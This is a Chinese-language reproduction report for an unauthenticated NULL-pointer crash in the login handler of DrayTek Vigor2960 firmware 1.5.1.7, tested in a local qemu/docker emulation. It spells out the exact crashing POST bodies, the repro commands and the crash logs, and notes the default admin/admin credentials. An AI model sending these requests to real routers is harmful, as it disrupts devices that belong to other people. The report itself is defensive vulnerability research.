# VULN-login-nullptr-crash —— DrayTek Vigor2960 1.5.1.7 未认证 `action=login` 缺/空表单字段触发 mainfunction.cgi SIGSEGV（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0 / 2026-09-01 20:42:20`，来自 `V2960_1517.all`）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=login` 处理（file offset 0x23a84）：用 `cgiGetValue` 取 `formusername` / `formpassword` / `formcaptcha` / `rtick` 后直接做 base64 解码与定长拷贝（0x3180：`formusername` 0x50、`formpassword` 0x80、`formcaptcha` 0x14），不检查返回是否为 NULL；任一字段缺失或为空即空指针解引用
- 触发：**未认证** POST `/cgi-bin/mainfunction.cgi`，body 为 `action=login` 并省略 `formcaptcha`、或把 `formusername`/`formpassword` 置空（4 个变体）
- 可观察现象（对照 → 触发）：
  - 对照：三字段齐全且非空 → HTTP 200，正文 `admin`（5 字节），容器 lighttpd 日志无新增 `signal 11` 记录
  - 触发：4 个变体分别得到 HTTP 500（lighttpd 369 字节错误页）或 HTTP 200 空 body，且容器 lighttpd 日志各自新增 `qemu: uncaught target signal 11 (Segmentation fault) - core dumped` 与 `(mod_cgi.c.*) cgi died, pid: ...` / `cleaning up CGI: process died with signal 11` 记录；崩溃后 lighttpd 仍存活（`GET /mobile/index.html` → HTTP 200，9776 字节）
- 证据（本目录）：
  - `evidence/VULN-login-nullptr-crash.pcap` —— 63 帧真实 dumpcap 抓包（sha256 `998fdb7fa2d883f9006f8a960321109960a85712dd6e78d957daa62aac6e40ca`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-login-nullptr-crash.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- **无需认证**：触发请求不带 Cookie
- 崩溃判据取两条独立证据：HTTP 侧（500 或 200 空 body）与容器内 vendor lighttpd 日志新增的 `signal 11` 记录（PoC 用 `docker exec <容器> cat /fw/tmp/log/lighttpd/lighttpd.out` 读取，容器名默认 `vigor2960-1517`，可用 `--container` / `VIGOR_CONTAINER` 覆盖）
- 该崩溃是**每请求一个 CGI 子进程**的 SIGSEGV，lighttpd 主进程存活；不构成 web 服务持续不可用
- 试验环境里验证码状态（`acc_ctrl.access_control.validation_code`）默认不强制；本 PoC 的对照请求用默认凭据 `admin/admin` + `formcaptcha=null` 走正常登录路径。即使验证码被前置的失败登录切到 `enable`，对照仍会得到 3 字节正常响应且不崩溃，判据不受影响
- 明确规定不覆盖：崩溃点的精确指令（未做 gdb 回溯定位具体空指针解引用指令）；其他 action 的入参校验；真机

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip`（sha256 `996316fa351d41c31ab68de364e5bf88c3f332e5873adf5bf9d5a8fa44cad185`）内 `V2960_1517.all`（sha256 `3367ec205f75bc0e02182f45d87484f0192f8951cb52866861820208d203584c`）；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7），容器内 `qemu-arm-static` + `chroot /fw` 跑 vendor lighttpd（mod_cgi 调 `mainfunction.cgi`）；镜像内 `ulimit -c 0`（LAB_CORE=1 才开 core），所以 `qemu` 仍打印 `uncaught target signal 11 ... - core dumped` 但不落 GB 级 core 文件
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`，验证完 `docker rm -f vigor2960-1517`
- lighttpd 日志在容器内 `/fw/tmp/log/lighttpd/lighttpd.out`（entrypoint 把 `chroot ... lighttpd -D` 的 stderr 重定向到此文件）
- 与真实设备的差异：qemu-user 仿真、无内核模块/无 `/proc`；崩溃日志前缀是 qemu-user 的 `qemu: uncaught target signal 11`

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/repro-verify.sh" "$PROJ/poc/vuln-login-nullptr-crash.py" \
     --target http://127.0.0.1:18096 --cve VULN-login-nullptr-crash \
     --project "$PROJ" --capture-port 18096 --update-manifest
docker rm -f vigor2960-1517
```

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-login-nullptr-crash.py --target http://127.0.0.1:18096 --container vigor2960-1517`（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头）。PoC 依赖本机 `docker exec` 读取容器内 lighttpd 日志作为崩溃判据；没有容器日志通道时判据不成立（PoC 会 FAIL，不伪装成功）。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-login-nullptr-crash.pcap`，63 帧，11000 字节，sha256 `998fdb7fa2d883f9006f8a960321109960a85712dd6e78d957daa62aac6e40ca`
- 本次运行 nonce：`RV-9706974080be901e3ff1b406`（见 `MANIFEST.json`；PCAP 原始字节里可检索到它，证明抓包来自本次 PoC 运行）
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18096`，started_at=`2026-12-21T05:11:59Z`，stopped_at=`2026-12-21T05:12:05Z`，tag=`rv-VULN-login-nullptr-crash-1797829919-1213032`
- 复核：`capinfos evidence/VULN-login-nullptr-crash.pcap`；`grep -a 'RV-9706974080be901e3ff1b406' evidence/VULN-login-nullptr-crash.pcap`
- 逐流摘要（`tshark -r ... -Y 'http.request'`，5 个 POST + 5 个响应）：

| 帧 | 请求 body（POST `/cgi-bin/mainfunction.cgi`，解码后） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=login&formusername=YWRtaW4=&formpassword=YWRtaW4=&formcaptcha=bnVsbA==&rtick=...`（对照，三字段齐全） | 10 | 200，`admin` |
| 20 | `action=login&formusername=YWRtaW4=&formpassword=YWRtaW4=&rtick=...`（缺 `formcaptcha`） | 22 | 500，369 B |
| 32 | `action=login&formusername=&formpassword=YWRtaW4=&formcaptcha=bnVsbA==&rtick=...`（`formusername` 空） | 34 | 500，369 B |
| 45 | `action=login&formusername=YWRtaW4=&formpassword=&formcaptcha=bnVsbA==&rtick=...`（`formpassword` 空） | 47 | 200，0 B |
| 57 | `action=login&formpassword=YWRtaW4=&formcaptcha=bnVsbA==&rtick=...`（缺 `formusername`） | 59 | 500，369 B |

### 5.2 关键响应 / 日志

- 对照（三字段齐全）：HTTP 200，正文 `admin`；lighttpd 日志 `signal 11` 行计数 3 → 3（无新增）
- 触发：4 个变体的 `signal 11` 行计数依次 3 → 4 → 5 → 7 → 8（每个触发都新增至少一条；空 `formpassword` 那次在等待窗口内同时拿到 `qemu` 行与 `cleaning up CGI ... signal 11` 两行）
- 本次运行在容器 lighttpd 日志中的新增记录原文（`docker exec vigor2960-1517 cat /fw/tmp/log/lighttpd/lighttpd.out`）：

```
qemu: uncaught target signal 11 (Segmentation fault) - core dumped
2026-12-21 05:12:02: (mod_cgi.c.601) cgi died, pid: 1875
qemu: uncaught target signal 11 (Segmentation fault) - core dumped
2026-12-21 05:12:03: (mod_cgi.c.601) cgi died, pid: 1902
qemu: uncaught target signal 11 (Segmentation fault) - core dumped
2026-12-21 05:12:03: (mod_cgi.c.1316) cleaning up CGI: process died with signal 11
qemu: uncaught target signal 11 (Segmentation fault) - core dumped
2026-12-21 05:12:04: (mod_cgi.c.601) cgi died, pid: 1958
```

（计数起点 3 是同一容器里先前验证未知 config 崩溃留下的记录；本次运行新增的是上表 05:12:02–05:12:04 的 4 次对应记录。）

- 崩溃后 `GET /mobile/index.html` → HTTP 200，9776 字节，确认 lighttpd 主进程存活

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 | `action=login` 三字段齐全（admin/admin + `formcaptcha=null`） | 200 正常响应，日志无新 `signal 11` | 200 正文 `admin`；计数 3→3 |
| 触发 1 | 省略 `formcaptcha` | CGI 崩溃 | 500（369 B）；计数 3→4 |
| 触发 2 | `formusername` 为空串 | CGI 崩溃 | 500（369 B）；计数 4→5 |
| 触发 3 | `formpassword` 为空串 | CGI 崩溃 | 200（0 B）；计数 5→7 |
| 触发 4 | 省略 `formusername` | CGI 崩溃 | 500（369 B）；计数 7→8 |
| 存活 | 触发后 `GET /mobile/index.html` | lighttpd 仍服务 | 200，9776 B |

## 7. 没测 / 未成功的部分（如实边界）

- 崩溃判据是“HTTP 500/空 body + 容器 lighttpd 日志新增 `signal 11` 行”，**未做 gdb 回溯**定位具体是哪个空指针解引用指令（hunt 阶段静态推断在 0x23a84 的 `cgiGetValue` 结果上，未动态证实到指令级）
- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证 1.5.1.6 是否同样存在该参数组合问题
- 验证期间容器日志已含此前其他验证的崩溃记录（计数起点 3），判据用**增量**而非绝对计数，归因见 §5.2 的 05:12:02–05:12:04 时间戳
- 影响限于每请求 CGI 子进程崩溃（lighttpd 存活），未证明可造成持续性 DoS；未做任何数据读取/篡改
- `evidence/VULN-login-nullptr-crash.pcap` 里可见对照请求的默认口令 `admin/admin` 的 base64（出厂默认、仅本地仿真）
- hunt 阶段的证据（sealed JSON、无 PCAP）在归档目录 `../draytek_vigor2960_1.5.1.7_build/hunt/findings/VULN-login-nullptr-crash.md`

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` file offset 0x23a84（login handler）、0x3180（base64 解码/定长拷贝）、0x22d18（`get_validation_code`）；反汇编存档 `../draytek_vigor2960_1.5.1.7_build/work/dis17.txt`
- CWE-476: NULL Pointer Dereference
